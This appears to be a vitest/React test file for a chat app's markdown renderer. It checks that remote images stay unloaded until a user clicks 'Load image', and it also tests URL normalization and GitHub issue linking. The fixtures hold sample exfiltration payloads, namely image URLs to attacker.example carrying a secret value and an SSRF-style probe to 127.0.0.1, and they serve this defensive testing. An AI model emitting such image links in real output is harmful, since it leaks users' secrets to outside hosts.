// @vitest-environment happy-dom
import { cleanup, fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  classifyRemoteChatImageUrl,
  classifyRemoteImageRefBlock,
  clearApprovedRemoteChatImageUrlsForTest
} from '#shared/native-chat/media/remote-chat-image-url'
import { NativeChatMarkdown } from '../../markdown/NativeChatMarkdown'
import { NativeChatLinkPeekContext } from '../../links/previews/native-chat-link-peek-context'
import { NativeChatMarkdownImageOwnerContext } from './native-chat-markdown-image-owner'
import { NativeChatImageAttachments } from './NativeChatImageAttachments'
import { resetLocalImageCacheState } from '@/components/editor/document-images/local-image-src-cache'

const OWNER = { fileLinkContext: null, runtimeContext: null, isVisible: true, sessionId: 'session' }
const DATA_GIF = 'data:image/gif;base64,R0lGODlhAQABAAAAACw='

beforeEach(() => {
  vi.stubGlobal(
    'IntersectionObserver',
    class {
      constructor(private readonly callback: IntersectionObserverCallback) {}
      observe(target: Element) {
        this.callback(
          // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: tests only inspect isIntersecting and target.
          [{ isIntersecting: true, target } as IntersectionObserverEntry],
          // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: tests never read the observer argument.
          this as unknown as IntersectionObserver
        )
      }
      unobserve() {}
      disconnect() {}
    }
  )
})

afterEach(() => {
  cleanup()
  resetLocalImageCacheState()
  clearApprovedRemoteChatImageUrlsForTest()
  vi.unstubAllGlobals()
  vi.restoreAllMocks()
})

describe('classifyRemoteChatImageUrl', () => {
  it('normalizes https, http, protocol-relative, and IDN hosts while excluding local and inline schemes', () => {
    expect(classifyRemoteChatImageUrl('https://bücher.example/p.png?token=secret')).toEqual({
      kind: 'https',
      url: 'https://xn--bcher-kva.example/p.png?token=secret',
      displayHost: 'xn--bcher-kva.example'
    })
    expect(classifyRemoteChatImageUrl('http://127.0.0.1:9999/p.png?k=1')).toEqual({
      kind: 'http',
      url: 'http://127.0.0.1:9999/p.png?k=1',
      displayHost: '127.0.0.1:9999'
    })
    expect(classifyRemoteChatImageUrl('//attacker.example/x.png?d=1')).toEqual({
      kind: 'https',
      url: 'https://attacker.example/x.png?d=1',
      displayHost: 'attacker.example'
    })
    expect(classifyRemoteChatImageUrl(DATA_GIF)).toBeNull()
    expect(classifyRemoteChatImageUrl('blob:https://example.invalid/1')).toBeNull()
    expect(classifyRemoteChatImageUrl('orca-media://local/1')).toBeNull()
    expect(
      classifyRemoteChatImageUrl(
        'orca-jira-image://attachment/00000000-0000-0000-0000-000000000000'
      )
    ).toBeNull()
    expect(classifyRemoteChatImageUrl('/tmp/shot.png')).toBeNull()
    expect(classifyRemoteImageRefBlock({ path: 'HTTPS://attacker.example/x.png?d=1' })).toEqual({
      kind: 'https',
      url: 'https://attacker.example/x.png?d=1',
      displayHost: 'attacker.example'
    })
    expect(classifyRemoteImageRefBlock({ path: '//server/share/local.png' })).toBeNull()
    expect(
      classifyRemoteImageRefBlock({ url: '   ', path: 'http://127.0.0.1:8080/a.png' })
    ).toEqual({
      kind: 'http',
      url: 'http://127.0.0.1:8080/a.png',
      displayHost: '127.0.0.1:8080'
    })
  })
})

describe('NativeChatMarkdown remote image gate', () => {
  it.each(['document', undefined] as const)(
    'does not auto-fetch remote https or http images in %s variant until user action',
    (variant) => {
      const content = [
        '![Status badge](https://attacker.example/exfil.png?secret=TOP_SECRET_VALUE)',
        '<img src="https://raw-html.example/p.png?leak=1" alt="Raw" />',
        '![Local probe](http://127.0.0.1:9999/ssrf.png?k=secret)'
      ].join('\n\n')
      const { container } = render(
        <NativeChatMarkdownImageOwnerContext value={OWNER}>
          <NativeChatMarkdown content={content} variant={variant} streaming />
        </NativeChatMarkdownImageOwnerContext>
      )

      expect(container.querySelectorAll('img')).toHaveLength(0)
      expect(container.textContent).not.toContain('TOP_SECRET_VALUE')
      expect(container.textContent).toContain('attacker.example')
      expect(container.textContent).toContain('raw-html.example')
      expect(container.textContent).toContain('127.0.0.1:9999')

      // Plain HTTP exposes only Open in browser (never Load image).
      expect(screen.getAllByRole('button', { name: 'Load image' })).toHaveLength(2)
      const openInBrowser = screen.getByRole('link', { name: 'Open in browser' })
      expect(openInBrowser.getAttribute('href')).toBe('http://127.0.0.1:9999/ssrf.png?k=secret')

      // Clicking Load image loads that specific https image in-place.
      fireEvent.click(screen.getAllByRole('button', { name: 'Load image' })[0])
      const imgs = container.querySelectorAll('img')
      expect(imgs).toHaveLength(1)
      expect(imgs[0]?.getAttribute('src')).toBe(
        'https://attacker.example/exfil.png?secret=TOP_SECRET_VALUE'
      )
    }
  )

  it('gates remote image-ref blocks in both url and path, normalizes protocol-relative loads, and remembers session approval', async () => {
    const { container, unmount } = render(
      <NativeChatImageAttachments
        blocks={[
          { type: 'image-ref', url: DATA_GIF, alt: 'inline.gif' },
          {
            type: 'image-ref',
            path: 'HTTPS://attacker.example/from-path.png?d=secret',
            alt: 'from-path.png'
          },
          {
            type: 'image-ref',
            url: '//cdn.example/proto-rel.png',
            alt: 'proto-rel.png'
          }
        ]}
        runtimeContext={null}
        enablePreview
      />
    )
    await waitFor(() => expect(container.querySelectorAll('img')).toHaveLength(1))
    expect(container.querySelector('img')?.getAttribute('src')).toBe(DATA_GIF)
    expect(screen.getAllByRole('button', { name: 'Load image' })).toHaveLength(2)
    expect(container.textContent).not.toContain('d=secret')

    // Approve both gated remote image-ref blocks and verify normalized URLs render.
    for (const button of screen.getAllByRole('button', { name: 'Load image' })) {
      fireEvent.click(button)
    }
    const srcs = [...container.querySelectorAll('img')].map((img) => img.getAttribute('src'))
    expect(srcs).toEqual([
      DATA_GIF,
      'https://attacker.example/from-path.png?d=secret',
      'https://cdn.example/proto-rel.png'
    ])

    // Opening the per-message viewer on a loaded remote image-ref must keep stable block identity without looping.
    fireEvent.click(screen.getByRole('button', { name: 'View image: proto-rel.png' }))
    expect(screen.getByRole('dialog').querySelector('img')?.getAttribute('src')).toBe(
      'https://cdn.example/proto-rel.png'
    )

    // Virtualized row unmount + remount preserves session approval without re-prompting.
    unmount()
    const remounted = render(
      <NativeChatImageAttachments
        blocks={[{ type: 'image-ref', url: '//cdn.example/proto-rel.png', alt: 'proto-rel.png' }]}
        runtimeContext={null}
        enablePreview
      />
    )
    expect(remounted.container.querySelector('img')?.getAttribute('src')).toBe(
      'https://cdn.example/proto-rel.png'
    )
  })
})

describe('NativeChatMarkdown links and bare GitHub references', () => {
  it('wraps linked images with image-link context instead of a bare anchor and keeps mixed-text links in one anchor', () => {
    const open = vi.spyOn(window, 'open').mockReturnValue(null)
    const { container } = render(
      <NativeChatMarkdownImageOwnerContext value={OWNER}>
        <NativeChatMarkdown
          content={[
            `[![Diagram](${DATA_GIF})](https://example.com/build)`,
            '[**bold** and plain](https://example.com/docs)'
          ].join('\n\n')}
        />
      </NativeChatMarkdownImageOwnerContext>
    )

    const linkedImageWrapper = container.querySelector(
      '[data-native-chat-link-href="https://example.com/build"]'
    )
    expect(linkedImageWrapper).not.toBeNull()
    const previewButton = screen.getByRole('button', { name: 'View image: Diagram' })
    expect(linkedImageWrapper?.contains(previewButton)).toBe(true)
    expect(previewButton.closest('a')).toBeNull()

    fireEvent(
      previewButton,
      new MouseEvent('auxclick', { bubbles: true, cancelable: true, button: 1 })
    )
    expect(open).toHaveBeenCalledWith('https://example.com/build', '_blank', 'noopener,noreferrer')

    const anchors = container.querySelectorAll('a')
    expect(anchors).toHaveLength(1)
    expect(anchors[0]?.getAttribute('href')).toBe('https://example.com/docs')
    expect(anchors[0]?.textContent).toBe('bold and plain')
    expect(anchors[0]?.querySelector('strong')?.textContent).toBe('bold')
  })

  it('linkifies bare #123 references in document replies and leaves non-document variants unlinked', () => {
    const peek = {
      githubRepo: {
        repo: {
          id: 'repo-1',
          path: '/repo/app',
          displayName: 'app',
          badgeColor: '#000',
          addedAt: 0
        },
        identityKeys: ['acme/app'],
        referenceRepo: { owner: 'acme', repo: 'app' }
      },
      githubRoutingAuthorityKey: null,
      webPreviews: null
    }

    const docView = render(
      <NativeChatLinkPeekContext value={peek}>
        <NativeChatMarkdown content="See #123 for details." variant="document" />
      </NativeChatLinkPeekContext>
    )
    const docLinks = docView.container.querySelectorAll('a')
    expect(docLinks).toHaveLength(1)
    expect(docLinks[0]?.textContent).toBe('#123')
    expect(docLinks[0]?.getAttribute('href')).toBe('https://github.com/acme/app/issues/123')
    docView.unmount()

    const compactView = render(
      <NativeChatLinkPeekContext value={peek}>
        <NativeChatMarkdown content="See #123 for details." />
      </NativeChatLinkPeekContext>
    )
    expect(compactView.container.querySelectorAll('a')).toHaveLength(0)
    expect(compactView.container.textContent).toContain('#123')
  })
})
